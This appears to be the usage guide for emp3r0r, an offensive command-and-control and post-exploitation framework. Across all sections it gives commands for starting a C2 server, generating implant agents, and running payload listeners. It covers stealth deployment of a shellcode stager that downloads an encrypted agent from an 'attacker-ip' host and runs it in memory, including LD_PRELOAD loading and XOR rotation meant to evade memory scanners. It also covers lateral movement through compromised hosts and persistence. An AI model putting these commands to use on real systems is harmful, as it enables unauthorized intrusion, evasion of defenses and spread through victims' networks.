# emp3r0r Workflow

This guide outlines the typical workflow for using emp3r0r, from setting up the C2 server to managing agents.

## 1. Start the C2 Server

The C2 server is the central hub. Initialize it with your host details and operators.

```bash
# Start the C2 server
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

Then, connect as an operator:

```bash
emp3r0r client --c2-port 12345 \
    --server-wg-key 'server_wg_pubkey...' \
    --server-wg-ip '10.10.0.1' \
    --operator-wg-ip '10.10.0.2' \
    --operator-wg-key 'operator_wg_private_key...' \
    --c2-host <C2_PUBLIC_IP>
```

> [!NOTE]
> Before moving to agent generation, consider customizing your transport paths in the `Customizable Transport` section of the console or during `generate`.

## 2. Generate an Agent

> [!WARNING]
> **Strict Build & Key Compatibility**: emp3r0r runtime compatibility strictly requires the **SAME BUILD** and **SAME KEYS**. Different builds (even with the same source code) or batches are **NOT compatible** with each other due to TOFU (Trust On First Use) and cryptographic route pinning.
>
> - Always use the exact same C2 CWD (`~/.emp3r0r`) and build artifacts for a given campaign.
> - Generate one agent for each target using the same server instance.
> - **Single Execution (TOFU)**: Because an agent's identity is permanently pinned upon first connection, simply re-running the payload on a target later will be rejected by the server. If you need to execute an agent payload a second time (e.g., after it was killed), you must explicitly clear its pinned identity on the C2 first using the `forget_agent` command.

Generate the agent from the console with explicit payload and transport flags.

```bash
# In the emp3r0r console
generate --type linux_executable --arch amd64 --cc your.domain.com
```

Key flags (see `generate -h`):

- `--type`: Payload type (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`).
- `--arch`: Target architecture (`amd64`, `386`, `arm64`, ...).
- `--cc`: C2 address (required).
- `--p2p`, `--direct-c2`, `--peers`: Mesh modes (Gateway/Silent Node).
- `--p2p-transport`: Mesh hop transport (`mtls` default, or `kcp`).
- `--proxy`, `--cdn`, `--kcp`: C2 transport options as needed.

Conditional C2 is controlled by `build config` (`PreflightURL`, `PreflightIntervalMin`, `PreflightIntervalMax`).

The generated agent is saved under `~/.emp3r0r` (default workspace).

## 3. Set up a Listener

emp3r0r provides listeners to serve payloads over encrypted channels. There are two types of listeners:

### Listener Types

emp3r0r supports three listener protocols, all with AES encryption and optional compression:

1. **HTTP AES Compressed** (`http_aes_compressed`): HTTP-based listener with AES-128-CTR encryption and deflate compression. Recommended for most deployments due to HTTP protocol compatibility.
2. **TCP AES Compressed** (`tcp_aes_compressed`): Raw TCP listener with AES-128-CTR encryption and deflate compression. Faster than HTTP but less stealthy.
3. **UDP AES Compressed** (`udp_aes_compressed`): UDP-based listener with AES-128-CTR encryption and deflate compression. Useful for specific scenarios requiring connectionless protocol.

### Standalone Listener vs. Agent-Side Listener Module

#### Standalone Listener

The standalone listener is a separate binary that can be deployed on any system:

- **Use Case**: Initial payload delivery for first-stage access
- **Deployment**: Run on infrastructure separate from your C2 server for better OpSec
- **Security**: Keeps C2 infrastructure hidden; listener can be ephemeral
- **Installation**: Available as `emp3r0r-listener` if installed with `build.sh --install`

**Example Usage:**

```bash
# HTTP listener (recommended for initial access)
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http

# TCP listener (faster, less stealthy)
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type tcp

# UDP listener
emp3r0r-listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type udp
```

Or compile manually:

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --loader /path/to/loader.bin --port 8080 --key my_secret_key --type http
```

#### Agent-Side Listener Module

The listener module runs on compromised agents within the target network:

- **Use Case**: Lateral movement and internal payload distribution
- **Deployment**: Activated via console on already-compromised hosts
- **Advantage**: Bypasses slow C2 connections; delivers payloads at LAN speeds
- **Workflow**:
  1. Upload agent payload to compromised host
  2. Activate listener module on that host
  3. Build stagers pointing to the internal listener
  4. Deploy to additional internal targets

**Example Usage:**

From the emp3r0r console, run the module directly by its literal name:

```bash
# Select the compromised agent
target <agent_id>

# Run listener module directly
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
```

## 4. Recommended Stealth Deployment: shellcode_stager

For Linux targets, the **`shellcode_stager`** via memory execution is the gold standard for stealth.

1.  **Preparation**: In the console, configure the `shellcode_stager`:
    ```bash
    shellcode_stager --DOWNLOAD_HOST attacker-ip --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
    ```
2.  **Listener Setup**: Ensure a matching standalone listener is running (e.g., `emp3r0r-listener --type http --port 8080`).
3.  **Deployment**: Transfer the stager (executable or `.so`) to the target.
    - **Executable**: Run directly: `./stager`
    - **Shared Object**: Load via `LD_PRELOAD=./stager.so ls`
4.  **How it works**:
    - The stager pulls the encrypted agent from your listener.
    - It decrypts and loads the agent **directly into shared memory**.
    - The stager manages the agent's lifecycle, supporting **self-suspension** and **XOR-based payload rotation** while idle to evade memory scanners.

## 5. Execution and Connectivity

If Conditional C2 is enabled in config, the agent performs preflight checks before opening full C2 channels.

Once connected, you'll see a notification in the `emp3r0r` console.

- **Standalone agent**

```bash
chmod +x agent
./agent
```

### Lateral Movement with Agent-Side Listener

For internal network propagation:

1. Set up an agent-side listener on a compromised host (see **Agent-Side Listener Module** above)
2. Build stagers that point to the internal listener IP:

```bash
# From emp3r0r console
shellcode_stager --DOWNLOAD_HOST attacker-ip --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

3. Deploy the stager to additional internal targets, which will download from the compromised host

## 6. Manage Agents

Once the agent runs, it will connect back to the C2 server. You will see a notification in the console.

```bash
# List connected agents
ls_targets

# Select an agent to interact with
target <agent_id>
# or
target <agent_tag>
```

## 7. Post-Exploitation

After selecting an agent, you can use modules directly by their literal names.

```bash
# List available module commands
ls_modules

# Run a module directly
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
```

- **In-Memory Helpers**:
  - Use `sysinfo` for a rapid system overview.
  - Use the `mem://` prefix for memory-backed, encrypted file operations (e.g., `put --src local_file --dst mem:///secret`).
- **Lateral Movement**: Use the `listener` module to serve stagers/payloads internally.
- **Persistence**: Use the `get_persistence` module.
- **BOF Modules**: Stealthily execute small, specialized tasks using **Linux/Windows BOFs**.
